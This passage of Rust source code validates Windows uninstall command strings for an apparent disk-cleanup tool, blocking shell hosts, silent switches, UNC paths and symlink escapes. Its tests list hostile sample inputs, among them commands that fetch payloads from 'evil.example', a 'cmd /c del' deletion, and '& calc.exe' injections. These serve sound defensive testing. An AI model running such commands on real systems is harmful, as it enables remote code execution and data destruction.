        if exe_end == trimmed.len() || trimmed.as_bytes()[exe_end].is_ascii_whitespace() {
            let exe = trimmed[..exe_end].trim();
            let rest = trimmed[exe_end..].trim();
            return Ok((exe.to_string(), rest.to_string()));
        }
        search_from = exe_end;
    }

    // Check if the first whitespace token is an unauthorized env var (e.g. `%COMSPEC% /c ...`)
    // or a forbidden shell/script host without `.exe` suffix (e.g. `cmd /c ...`, `powershell ...`).
    let first_tok = trimmed.split_whitespace().next().unwrap_or("");
    if first_tok.starts_with('%') {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            format!("硬拒绝未授权的环境变量命令前缀 '{first_tok}'"),
        ));
    }
    if is_forbidden_host_token(first_tok) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ForbiddenHostExecutable,
            format!("硬拒绝禁止的命令/脚本宿主 '{first_tok}'"),
        ));
    }

    Err(UninstallerRejection::new(
        UninstallerRejectCode::InvalidExecutablePath,
        "UninstallString 未指向合法的 .exe 本地卸载程序或 msiexec.exe",
    ))
}

fn expand_narrow_trusted_exe_prefix(
    raw_exe: &str,
    guard: &PathGuard,
) -> Result<String, UninstallerRejection> {
    if !raw_exe.starts_with('%') {
        return Ok(raw_exe.to_string());
    }
    let Some(end_pct) = raw_exe[1..].find('%') else {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            "可执行路径包含未闭合的环境变量占位符",
        ));
    };
    let var_name = &raw_exe[1..1 + end_pct];
    let rest = &raw_exe[2 + end_pct..];
    if !rest.is_empty() && !rest.starts_with('\\') && !rest.starts_with('/') {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            "环境变量前缀后必须紧跟路径分隔符",
        ));
    }

    let upper = var_name.to_ascii_uppercase();
    let replacement = match upper.as_str() {
        "SYSTEMROOT" | "WINDIR" => Some(guard.windows_root().to_string()),
        "PROGRAMFILES" => guard.program_files_roots().first().cloned(),
        "PROGRAMFILES(X86)" => guard
            .program_files_roots()
            .iter()
            .find(|r| r.contains("(x86)"))
            .cloned()
            .or_else(|| guard.program_files_roots().get(1).cloned()),
        "LOCALAPPDATA" => guard.local_app_data().map(ToString::to_string),
        _ => None,
    };

    match replacement {
        Some(base) => Ok(format!("{base}{rest}")),
        None => Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            format!("硬拒绝未授权的环境变量前缀 '%{var_name}%'"),
        )),
    }
}

fn split_safe_argv(raw: &str) -> Result<Vec<String>, UninstallerRejection> {
    let mut args = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    let mut token_started = false;

    for ch in raw.chars() {
        match ch {
            '"' => {
                in_quotes = !in_quotes;
                token_started = true;
            }
            c if c.is_whitespace() && !in_quotes => {
                if token_started {
                    args.push(std::mem::take(&mut cur));
                    token_started = false;
                }
            }
            other => {
                cur.push(other);
                token_started = true;
            }
        }
    }

    if in_quotes {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::InvalidArguments,
            "卸载参数存在未闭合的双引号",
        ));
    }
    if token_started {
        args.push(cur);
    }

    if args.len() > MAX_UNINSTALL_ARG_COUNT {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::InvalidArguments,
            format!(
                "卸载参数数量（{}）超过安全上限（{MAX_UNINSTALL_ARG_COUNT}）",
                args.len()
            ),
        ));
    }
    for arg in &args {
        if arg.len() > MAX_UNINSTALL_ARG_LEN {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::InvalidArguments,
                format!("单个卸载参数超过安全长度上限（{MAX_UNINSTALL_ARG_LEN} 字节）"),
            ));
        }
    }
    Ok(args)
}

fn is_msiexec_reference(expanded_exe: &str, guard: &PathGuard) -> bool {
    let lower = expanded_exe.trim().to_ascii_lowercase();
    if lower == "msiexec" || lower == "msiexec.exe" {
        return true;
    }
    if let Ok(canonical) = canonicalize_action_path(expanded_exe) {
        let sys32 = format!(r"{}\system32\msiexec.exe", guard.windows_root());
        let syswow64 = format!(r"{}\syswow64\msiexec.exe", guard.windows_root());
        return canonical == sys32 || canonical == syswow64;
    }
    false
}

fn validate_msiexec_invocation(
    args: &[String],
    guard: &PathGuard,
    verify_on_disk: bool,
) -> Result<ValidatedUninstaller, UninstallerRejection> {
    // Reject silent switches anywhere in msiexec args with a dedicated error code.
    for arg in args {
        if is_forbidden_silent_switch(arg) {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::SilentSwitchForbidden,
                format!("硬拒绝静默/无人值守卸载参数 '{arg}'，官方卸载必须保持交互透明"),
            ));
        }
    }

    let (mode_flag, guid_raw) = match args {
        [single] => {
            let trimmed = single.trim();
            if trimmed.len() < 40 {
                return Err(UninstallerRejection::new(
                    UninstallerRejectCode::InvalidMsiExecSyntax,
                    "msiexec 仅允许严格交互式 /X{GUID} 或 /I{GUID} 参数",
                ));
            }
            let prefix = &trimmed[..2];
            let mode = normalize_msi_mode_flag(prefix).ok_or_else(|| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidMsiExecSyntax,
                    "msiexec 仅允许 /X{GUID} 或 /I{GUID} 卸载/修改参数",
                )
            })?;
            (mode, &trimmed[2..])
        }
        [flag, guid] => {
            let mode = normalize_msi_mode_flag(flag.trim()).ok_or_else(|| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidMsiExecSyntax,
                    "msiexec 仅允许 /X {GUID} 或 /I {GUID} 参数",
                )
            })?;
            (mode, guid.trim())
        }
        _ => {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::InvalidMsiExecSyntax,
                "msiexec 仅允许单一交互式 /X{GUID} 或 /I{GUID} 参数，禁止附带额外开关或属性",
            ));
        }
    };

    if !is_strict_braced_guid(guid_raw) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::InvalidMsiExecSyntax,
            format!("msiexec 参数 '{guid_raw}' 不是标准 {{GUID}} 产品代码，禁止远程或路径参数"),
        ));
    }

    let guid_upper = guid_raw.to_ascii_uppercase();
    let canonical_arg = format!("{mode_flag}{guid_upper}");
    let system32_dir = PathBuf::from(format!(r"{}\system32", guard.windows_root()));
    let msiexec_path = system32_dir.join("msiexec.exe");

    let validated = ValidatedUninstaller {
        kind: ValidatedUninstallerKind::MsiExec {
            product_code_guid: guid_upper,
            mode_flag: mode_flag.to_string(),
        },
        preview_command: format!("\"{}\" {}", msiexec_path.display(), canonical_arg),
        executable_path: msiexec_path,
        args: vec![canonical_arg],
        working_dir: system32_dir,
    };

    if verify_on_disk {
        verify_validated_uninstaller_on_disk(&validated, guard)?;
    }

    Ok(validated)
}

fn validate_local_app_uninstaller(
    expanded_exe: &str,
    args: &[String],
    install_location: Option<&str>,
    guard: &PathGuard,
    verify_on_disk: bool,
) -> Result<ValidatedUninstaller, UninstallerRejection> {
    // Reject forbidden shell/script hosts even before canonicalization (e.g. bare `cmd.exe`).
    if is_forbidden_host_token(expanded_exe) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ForbiddenHostExecutable,
            format!("硬拒绝禁止的脚本或系统宿主 '{expanded_exe}'"),
        ));
    }

    let canonical_exe = canonicalize_action_path(expanded_exe).map_err(|err| {
        UninstallerRejection::new(
            UninstallerRejectCode::InvalidExecutablePath,
            format!("卸载器路径非法：{err}"),
        )
    })?;

    if canonical_exe.starts_with(r"\\") {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::UncPathForbidden,
            "禁止从 UNC 网络路径启动卸载器",
        ));
    }

    if !canonical_exe.ends_with(".exe") {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::InvalidExecutablePath,
            "仅允许本地 .exe 交互式卸载程序",
        ));
    }

    let leaf = canonical_exe
        .rsplit_once('\\')
        .map(|(_, l)| l)
        .unwrap_or(&canonical_exe);
    if is_forbidden_host_token(leaf) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ForbiddenHostExecutable,
            format!("硬拒绝禁止的命令/脚本宿主可执行文件 '{leaf}'"),
        ));
    }

    // Must NOT reside under C:\Windows, WindowsApps, LocalAppData\Packages, cloud sync, WSL,
    // anti-cheat, or OS-excluded Program Files subtrees.
    if is_exact_or_under(&canonical_exe, guard.windows_root()) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::BlacklistBlocked,
            "除白名单 System32\\msiexec.exe 外，禁止启动 C:\\Windows 子树内任意程序",
        ));
    }
    if let Some(ac) = matching_anti_cheat_segment(&canonical_exe) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::BlacklistBlocked,
            format!("禁止启动反作弊目录 '{ac}' 内程序"),
        ));
    }
    if let Ok(Some(violation)) = guard.check_delete_violation(&canonical_exe) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::BlacklistBlocked,
            format!("卸载器路径命中系统保护黑名单：{}", violation.reason),
        ));
    }
    if let Some(os_excl) = guard.matching_privileged_junction_os_exclusion(&canonical_exe) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::BlacklistBlocked,
            format!("卸载器位于受保护的 Windows 系统程序目录 '{os_excl}' 内"),
        ));
    }

    // Validate arguments: no silent flags, no UNC paths, no URL/protocol injection.
    for arg in args {
        if is_forbidden_silent_switch(arg) {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::SilentSwitchForbidden,
                format!("硬拒绝静默/无人值守卸载参数 '{arg}'，官方卸载必须保持交互透明"),
            ));
        }
        if arg.starts_with(r"\\") || arg.starts_with("//") || arg.contains(r"\\") {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::UncPathForbidden,
                format!("卸载参数包含禁止的 UNC 路径：'{arg}'"),
            ));
        }
        let lower_arg = arg.to_ascii_lowercase();
        if lower_arg.contains("http://")
            || lower_arg.contains("https://")
            || lower_arg.contains("ftp://")
            || lower_arg.contains("file://")
            || lower_arg.contains("ms-msdt:")
            || lower_arg.contains("javascript:")
        {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::InvalidArguments,
                format!("卸载参数包含禁止的网络 URL 或脚本协议：'{arg}'"),
            ));
        }
    }

    // Must lie strictly inside one of the authorized local application roots.
    let allowed_roots = build_allowed_uninstaller_roots(install_location, guard);
    let matched_root = allowed_roots
        .iter()
        .find(|root| is_strictly_under(&canonical_exe, root))
        .cloned()
        .ok_or_else(|| {
            UninstallerRejection::new(
                UninstallerRejectCode::OutsideAllowedAppRoots,
                format!(
                    "本地卸载器 '{}' 不在软件安装目录、Program Files 或 %LOCALAPPDATA%\\Programs 白名单根内",
                    canonical_exe
                ),
            )
        })?;

    let exe_path = PathBuf::from(&canonical_exe);
    let working_dir = exe_path
        .parent()
        .map(Path::to_path_buf)
        .unwrap_or_else(|| PathBuf::from(&matched_root));
    let preview_command = if args.is_empty() {
        format!("\"{}\"", exe_path.display())
    } else {
        format!(
            "\"{}\" {}",
            exe_path.display(),
            format_windows_shell_parameters(args)
        )
    };

    let validated = ValidatedUninstaller {
        kind: ValidatedUninstallerKind::LocalAppUninstaller { matched_root },
        executable_path: exe_path,
        args: args.to_vec(),
        working_dir,
        preview_command,
    };

    if verify_on_disk {
        verify_validated_uninstaller_on_disk(&validated, guard)?;
    }

    Ok(validated)
}

fn build_allowed_uninstaller_roots(
    install_location: Option<&str>,
    guard: &PathGuard,
) -> Vec<String> {
    let mut roots = Vec::new();
    if let Some(loc) = install_location {
        if let Ok(norm) = canonicalize_action_path(loc) {
            // Only accept a concrete local non-blacklisted directory (depth >= 2 after drive)
            // as an app's own install_location.
            if !norm.starts_with(r"\\")
                && !is_exact_or_under(&norm, guard.windows_root())
                && matching_anti_cheat_segment(&norm).is_none()
                && guard.check_delete_violation(&norm).ok().flatten().is_none()
                && norm.split('\\').count() >= 3
            {
                roots.push(norm);
            }
        }
    }
    for pf in guard.program_files_roots() {
        if !roots.contains(pf) {
            roots.push(pf.clone());
        }
    }
    if let Some(local) = guard.local_app_data() {
        let local_programs = format!(r"{local}\programs");
        if !roots.contains(&local_programs) {
            roots.push(local_programs);
        }
    }
    roots
}

/// On-disk anti-symlink / anti-TOCTOU verification for a [`ValidatedUninstaller`].
pub fn verify_validated_uninstaller_on_disk(
    validated: &ValidatedUninstaller,
    guard: &PathGuard,
) -> Result<(), UninstallerRejection> {
    let meta = fs::symlink_metadata(&validated.executable_path).map_err(|err| {
        if err.kind() == std::io::ErrorKind::NotFound {
            UninstallerRejection::new(
                UninstallerRejectCode::ExecutableNotFoundOnDisk,
                format!(
                    "本地卸载程序在磁盘上不存在：'{}'",
                    validated.executable_path.display()
                ),
            )
        } else {
            UninstallerRejection::new(
                UninstallerRejectCode::InvalidExecutablePath,
                format!(
                    "无法读取卸载程序元数据 '{}': {err}",
                    validated.executable_path.display()
                ),
            )
        }
    })?;

    if is_metadata_reparse_point(&meta) {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ReparsePointForbidden,
            format!(
                "拒绝启动符号链接或重解析点卸载程序：'{}'",
                validated.executable_path.display()
            ),
        ));
    }
    if !meta.is_file() {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::InvalidExecutablePath,
            format!(
                "卸载程序目标不是常规文件：'{}'",
                validated.executable_path.display()
            ),
        ));
    }

    match &validated.kind {
        ValidatedUninstallerKind::MsiExec { .. } => {
            let real = fs::canonicalize(&validated.executable_path).map_err(|err| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidExecutablePath,
                    format!("无法解析 msiexec.exe 真实路径：{err}"),
                )
            })?;
            let real_norm = canonicalize_action_path(&real.to_string_lossy()).map_err(|err| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidExecutablePath,
                    format!("msiexec.exe 真实路径非法：{err}"),
                )
            })?;
            let expected = format!(r"{}\system32\msiexec.exe", guard.windows_root());
            if real_norm != expected {
                return Err(UninstallerRejection::new(
                    UninstallerRejectCode::ReparsePointForbidden,
                    format!("msiexec.exe 真实路径 '{real_norm}' 与系统路径 '{expected}' 不一致"),
                ));
            }
        }
        ValidatedUninstallerKind::LocalAppUninstaller { matched_root } => {
            // Check EVERY ancestor directory from `executable_path.parent()` all the way up to
            // the drive root (NOT stopping at `matched_root`) so an ancestor Junction above
            // `matched_root` (e.g. `C:\Apps\LinkToPF\Windows Defender`) cannot redirect execution
            // into OS-excluded or anti-cheat directories. Fail closed on metadata errors.
            let mut cursor = validated.executable_path.parent();
            while let Some(dir) = cursor {
                if dir.parent().is_none() {
                    break;
                }
                let dir_meta = fs::symlink_metadata(dir).map_err(|err| {
                    UninstallerRejection::new(
                        UninstallerRejectCode::ReparsePointForbidden,
                        format!(
                            "无法核验卸载程序祖先目录 '{}' 的重解析属性（Fail-Closed 拒绝）：{err}",
                            dir.display()
                        ),
                    )
                })?;
                if is_metadata_reparse_point(&dir_meta) {
                    return Err(UninstallerRejection::new(
                        UninstallerRejectCode::ReparsePointForbidden,
                        format!(
                            "卸载程序祖先目录 '{}' 为重解析点/Junction，拒绝启动",
                            dir.display()
                        ),
                    ));
                }
                cursor = dir.parent();
            }

            let real = fs::canonicalize(&validated.executable_path).map_err(|err| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidExecutablePath,
                    format!("无法解析本地卸载器真实路径：{err}"),
                )
            })?;
            let real_norm = canonicalize_action_path(&real.to_string_lossy()).map_err(|err| {
                UninstallerRejection::new(
                    UninstallerRejectCode::InvalidExecutablePath,
                    format!("本地卸载器真实路径非法：{err}"),
                )
            })?;
            // Resolve `matched_root` as well (e.g. if `TEMP` uses 8.3 short paths in tests).
            let real_root_norm = fs::canonicalize(matched_root)
                .ok()
                .and_then(|p| canonicalize_action_path(&p.to_string_lossy()).ok())
                .unwrap_or_else(|| matched_root.clone());

            if !is_strictly_under(&real_norm, &real_root_norm) {
                return Err(UninstallerRejection::new(
                    UninstallerRejectCode::ReparsePointForbidden,
                    format!(
                        "本地卸载器真实路径 '{real_norm}' 逃逸出白名单根目录 '{real_root_norm}'"
                    ),
                ));
            }
            let delete_violation = match guard.check_delete_violation(&real_norm) {
                Ok(Some(_)) | Err(_) => true,
                Ok(None) => false,
            };
            if is_exact_or_under(&real_norm, guard.windows_root())
                || delete_violation
                || guard
                    .matching_privileged_junction_os_exclusion(&real_norm)
                    .is_some()
                || matching_anti_cheat_segment(&real_norm).is_some()
            {
                return Err(UninstallerRejection::new(
                    UninstallerRejectCode::BlacklistBlocked,
                    format!(
                        "本地卸载器真实路径 '{real_norm}' 落入受保护系统黑名单、OS 排除目录或反作弊目录"
                    ),
                ));
            }
            let real_leaf = real_norm
                .rsplit_once('\\')
                .map(|(_, l)| l)
                .unwrap_or(&real_norm);
            if is_forbidden_host_token(real_leaf) {
                return Err(UninstallerRejection::new(
                    UninstallerRejectCode::ForbiddenHostExecutable,
                    format!("本地卸载器真实目标为禁止宿主 '{real_leaf}'"),
                ));
            }
        }
    }

    Ok(())
}

fn is_forbidden_host_token(token: &str) -> bool {
    let trimmed = token.trim().trim_matches('"');
    let leaf = trimmed
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(trimmed)
        .to_ascii_lowercase();
    if FORBIDDEN_UNINSTALL_HOST_EXES.contains(&leaf.as_str()) {
        return true;
    }
    let with_exe = format!("{leaf}.exe");
    FORBIDDEN_UNINSTALL_HOST_EXES.contains(&with_exe.as_str())
}

fn is_forbidden_silent_switch(arg: &str) -> bool {
    let lower = arg.trim().to_ascii_lowercase();
    if FORBIDDEN_SILENT_SWITCHES.contains(&lower.as_str()) {
        return true;
    }
    // Catch msiexec modifiers (`/qn+`, `/qn-`, `/qb!`, `/qb-`, `/qr`, `/q:a`, etc.)
    // and key=value forms (`/silent=1`, `--quiet=true`).
    if let Some(rest) = lower.strip_prefix('/').or_else(|| lower.strip_prefix('-')) {
        let rest = rest.strip_prefix('-').unwrap_or(rest);
        if rest.starts_with("qn")
            || rest.starts_with("qb")
            || rest.starts_with("qr")
            || rest.starts_with("q:")
            || rest.starts_with("quiet=")
            || rest.starts_with("silent=")
            || rest.starts_with("verysilent=")
            || rest.starts_with("passive=")
        {
            return true;
        }
    }
    false
}

fn normalize_msi_mode_flag(raw: &str) -> Option<&'static str> {
    match raw.to_ascii_uppercase().as_str() {
        "/X" | "-X" => Some("/X"),
        "/I" | "-I" => Some("/I"),
        _ => None,
    }
}

/// Validates a strict 38-char braced GUID `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}`.
pub fn is_strict_braced_guid(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 38 || b[0] != b'{' || b[37] != b'}' {
        return false;
    }
    for (idx, &ch) in b[1..37].iter().enumerate() {
        if matches!(idx, 8 | 13 | 18 | 23) {
            if ch != b'-' {
                return false;
            }
        } else if !ch.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn format_windows_shell_parameters(args: &[String]) -> String {
    args.iter()
        .map(|arg| {
            if arg.is_empty() || arg.chars().any(|c| c.is_whitespace() || c == '"') {
                let mut out = String::with_capacity(arg.len() + 2);
                out.push('"');
                let mut backslashes = 0usize;
                for ch in arg.chars() {
                    if ch == '\\' {
                        backslashes += 1;
                    } else if ch == '"' {
                        for _ in 0..(backslashes * 2 + 1) {
                            out.push('\\');
                        }
                        out.push('"');
                        backslashes = 0;
                    } else {
                        for _ in 0..backslashes {
                            out.push('\\');
                        }
                        backslashes = 0;
                        out.push(ch);
                    }
                }
                for _ in 0..(backslashes * 2) {
                    out.push('\\');
                }
                out.push('"');
                out
            } else {
                arg.clone()
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

#[inline]
fn is_exact_or_under(path: &str, root: &str) -> bool {
    if path == root {
        return true;
    }
    path.strip_prefix(root)
        .is_some_and(|rest| rest.starts_with('\\'))
}

#[inline]
fn is_strictly_under(path: &str, root: &str) -> bool {
    path.len() > root.len() + 1 && is_exact_or_under(path, root)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::restart_manager::{LockingAppType, LockingProcess, MockLockInspector};

    fn test_guard() -> PathGuard {
        PathGuard::from_user_profile(r"C:\Users\Alice")
    }

    fn base_win32_input(
        uninst: Option<&str>,
        install_loc: Option<&str>,
    ) -> UninstallTargetEligibilityInput {
        UninstallTargetEligibilityInput {
            software_id: "win32:acme".to_string(),
            display_name: "Acme App".to_string(),
            install_kind: UninstallEligibilityKind::Win32,
            is_system_component: false,
            is_inbox_store_app: false,
            install_location: install_loc.map(ToString::to_string),
            uninstall_string: uninst.map(ToString::to_string),
        }
    }

    #[test]
    fn eligibility_rejects_system_inbox_and_rule_only_targets() {
        let mut sys_comp = base_win32_input(None, None);
        sys_comp.is_system_component = true;
        assert_eq!(
            check_uninstall_target_eligibility(&sys_comp),
            Err(UninstallIneligibleReason::SystemComponent)
        );

        let mut inbox = base_win32_input(None, None);
        inbox.install_kind = UninstallEligibilityKind::Appx;
        inbox.is_inbox_store_app = true;
        assert_eq!(
            check_uninstall_target_eligibility(&inbox),
            Err(UninstallIneligibleReason::InboxStoreApp)
        );

        let mut sys_kind = base_win32_input(None, None);
        sys_kind.install_kind = UninstallEligibilityKind::System;
        assert_eq!(
            check_uninstall_target_eligibility(&sys_kind),
            Err(UninstallIneligibleReason::SystemInstallKind)
        );

        let mut rule_only = base_win32_input(None, None);
        rule_only.install_kind = UninstallEligibilityKind::RuleOnly;
        assert_eq!(
            check_uninstall_target_eligibility(&rule_only),
            Err(UninstallIneligibleReason::RuleOnlySoftware)
        );
    }

    #[test]
    fn default_plan_recommends_ms_settings_and_appx_auto_downgrades() {
        let guard = test_guard();
        let win32 = base_win32_input(
            Some(r"MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}"),
            Some(r"C:\Program Files\Acme"),
        );
        let plan = resolve_uninstall_launch_plan(
            &win32,
            UninstallLaunchMethod::MsSettings,
            false,
            &guard,
            false,
        )
        .unwrap();
        assert_eq!(plan.method, UninstallLaunchMethod::MsSettings);
        assert_eq!(
            plan.settings_uri.as_deref(),
            Some(WINDOWS_APPS_FEATURES_URI)
        );
        assert!(!plan.downgraded_from_validated);

        // Unconfirmed ValidatedUninstaller downgrades safely to ms-settings.
        let unconfirmed = resolve_uninstall_launch_plan(
            &win32,
            UninstallLaunchMethod::ValidatedUninstaller,
            false,
            &guard,
            false,
        )
        .unwrap();
        assert_eq!(unconfirmed.method, UninstallLaunchMethod::MsSettings);
        assert!(unconfirmed.downgraded_from_validated);
        assert_eq!(
            unconfirmed.downgrade_reason.as_ref().map(|r| r.code),
            Some(UninstallerRejectCode::ConfirmationRequired)
        );

        // Appx always downgrades to ms-settings even if confirmed.
        let mut appx = base_win32_input(None, None);
        appx.install_kind = UninstallEligibilityKind::Appx;
        let appx_plan = resolve_uninstall_launch_plan(
            &appx,
            UninstallLaunchMethod::ValidatedUninstaller,
            true,
            &guard,
            false,
        )
        .unwrap();
        assert_eq!(appx_plan.method, UninstallLaunchMethod::MsSettings);
        assert!(appx_plan.downgraded_from_validated);
        assert_eq!(
            appx_plan.downgrade_reason.as_ref().map(|r| r.code),
            Some(UninstallerRejectCode::NotWin32)
        );
    }

    #[test]
    fn accepts_strict_interactive_msiexec_and_rejects_silent_or_extra_args() {
        let guard = test_guard();
        let ok_x = validate_win32_uninstall_string(
            r"MsiExec.exe /x{12345678-1234-1234-1234-1234567890ab}",
            None,
            &guard,
            false,
        )
        .expect("interactive /x{GUID} must pass");
        assert_eq!(
            ok_x.executable_path,
            PathBuf::from(r"c:\windows\system32\msiexec.exe")
        );
        assert_eq!(ok_x.args, vec!["/X{12345678-1234-1234-1234-1234567890AB}"]);

        let ok_i_spaced = validate_win32_uninstall_string(
            r"%SystemRoot%\System32\msiexec.exe /I {ABCDEF01-2345-6789-ABCD-EF0123456789}",
            None,
            &guard,
            false,
        )
        .expect("interactive /I {GUID} must pass");
        assert_eq!(
            ok_i_spaced.args,
            vec!["/I{ABCDEF01-2345-6789-ABCD-EF0123456789}"]
        );

        // Reject silent /qn, /quiet, /passive, extra properties, and remote MSI URLs.
        for bad in [
            r"msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} /qn",
            r"msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} /quiet",
            r"msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} /qb!",
            r"msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} /passive",
            r"msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} REBOOT=ReallySuppress",
            r"msiexec.exe /i https://evil.example/payload.msi",
            r"msiexec.exe /x \\evil-host\share\app.msi",
        ] {
            let err = validate_win32_uninstall_string(bad, None, &guard, false)
                .expect_err(&format!("must reject: {bad}"));
            assert!(
                matches!(
                    err.code,
                    UninstallerRejectCode::SilentSwitchForbidden
                        | UninstallerRejectCode::InvalidMsiExecSyntax
                ),
                "unexpected reject code for {bad}: {err:?}"
            );
        }
    }

    #[test]
    fn hard_rejects_shell_hosts_metachars_unc_silent_flags_and_outside_roots() {
        let guard = test_guard();
        let install_loc = Some(r"C:\Program Files\Acme");

        let attack_cases: &[(&str, UninstallerRejectCode)] = &[
            (
                r#"cmd.exe /c del /f /q C:\foo"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"C:\Windows\System32\cmd.exe /c calc.exe"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"powershell.exe -EncodedCommand AAAA"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"pwsh.exe -File C:\Program Files\Acme\uninst.ps1"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"wscript.exe C:\Program Files\Acme\uninst.vbs"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"cscript.exe C:\Program Files\Acme\uninst.js"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"rundll32.exe C:\Program Files\Acme\u.dll,Entry"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#"mshta.exe http://evil.example/x.hta"#,
                UninstallerRejectCode::ForbiddenHostExecutable,
            ),
            (
                r#""C:\Program Files\Acme\unins000.exe" & calc.exe"#,
                UninstallerRejectCode::ControlCharOrMetachar,
            ),
            (
                r#""C:\Program Files\Acme\unins000.exe" | whoami"#,
                UninstallerRejectCode::ControlCharOrMetachar,
            ),
            (
                r#""C:\Program Files\Acme\unins000.exe"; calc.exe"#,
                UninstallerRejectCode::ControlCharOrMetachar,
            ),
            (
                "\"C:\\Program Files\\Acme\\unins000.exe\"\ncalc.exe",
                UninstallerRejectCode::ControlCharOrMetachar,
            ),
            (
                r#"\\attacker\share\unins000.exe"#,
                UninstallerRejectCode::UncPathForbidden,
            ),
            (
                r#""C:\Program Files\Acme\unins000.exe" /VERYSILENT"#,
                UninstallerRejectCode::SilentSwitchForbidden,
            ),
            (
                r#""C:\Program Files\Acme\unins000.exe" /S"#,
                UninstallerRejectCode::SilentSwitchForbidden,
            ),
            (
                r#""C:\Users\Alice\Downloads\random_setup.exe""#,
                UninstallerRejectCode::OutsideAllowedAppRoots,
            ),
            (
                r#"%COMSPEC% /c echo hi"#,
                UninstallerRejectCode::EnvVarInjectionForbidden,
            ),
            (
                r#""C:\Program Files\WindowsApps\App\uninst.exe""#,
                UninstallerRejectCode::BlacklistBlocked,
            ),
        ];

        for &(raw, expected_code) in attack_cases {
            let err = validate_win32_uninstall_string(raw, install_loc, &guard, false)
                .expect_err(&format!("must reject attack string: {raw}"));
            assert_eq!(
                err.code, expected_code,
                "wrong rejection code for {raw}: got {err:?}"
            );
        }
    }

    #[test]
    fn accepts_valid_local_app_uninstaller_on_disk_and_blocks_symlink_escape() {
        let unique = format!(
            "diskpulse-e62a-uninst-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        );
        let root = std::env::temp_dir().join(unique);
        let app_dir = root.join("AcmeApp");
        fs::create_dir_all(&app_dir).unwrap();
        let uninst_exe = app_dir.join("unins000.exe");
        fs::write(&uninst_exe, b"MZfake").unwrap();

        let guard = test_guard();
        let raw = format!("\"{}\" --uninstall", uninst_exe.display());
        let validated =
            validate_win32_uninstall_string(&raw, Some(&app_dir.to_string_lossy()), &guard, true)
                .expect("real local uninstaller inside install_location must pass");
        assert_eq!(validated.args, vec!["--uninstall"]);

        // Launch via mock launcher and confirm receipt.
        let plan = resolve_uninstall_launch_plan(
            &base_win32_input(Some(&raw), Some(&app_dir.to_string_lossy())),
            UninstallLaunchMethod::ValidatedUninstaller,
            true,
            &guard,
            true,
        )
        .unwrap();
        assert_eq!(plan.method, UninstallLaunchMethod::ValidatedUninstaller);
        let mock = MockUninstallLauncher::succeeding();
        let receipt = execute_uninstall_launch(&plan, &guard, &mock).unwrap();
        assert_eq!(receipt.method, UninstallLaunchMethod::ValidatedUninstaller);
        assert_eq!(mock.recorded_launches().len(), 1);

        // Missing file on disk must fail when verify_on_disk = true.
        let missing_raw = format!("\"{}\"", app_dir.join("missing.exe").display());
        let missing_err = validate_win32_uninstall_string(
            &missing_raw,
            Some(&app_dir.to_string_lossy()),
            &guard,
            true,
        )
        .expect_err("missing exe must fail on-disk check");
        assert_eq!(
            missing_err.code,
            UninstallerRejectCode::ExecutableNotFoundOnDisk
        );

        // NTFS Junction directory inside install_location pointing outside must be blocked on disk.
        let outside_dir = root.join("OutsideEscape");
        fs::create_dir_all(&outside_dir).unwrap();
        fs::write(outside_dir.join("escape_uninst.exe"), b"MZfake").unwrap();
        let junction_dir = app_dir.join("LinkedSub");
        if crate::junction::create_junction(&junction_dir, &outside_dir).is_ok() {
            let escaped_exe = junction_dir.join("escape_uninst.exe");
            let escaped_raw = format!("\"{}\"", escaped_exe.display());
            let junc_err = validate_win32_uninstall_string(
                &escaped_raw,
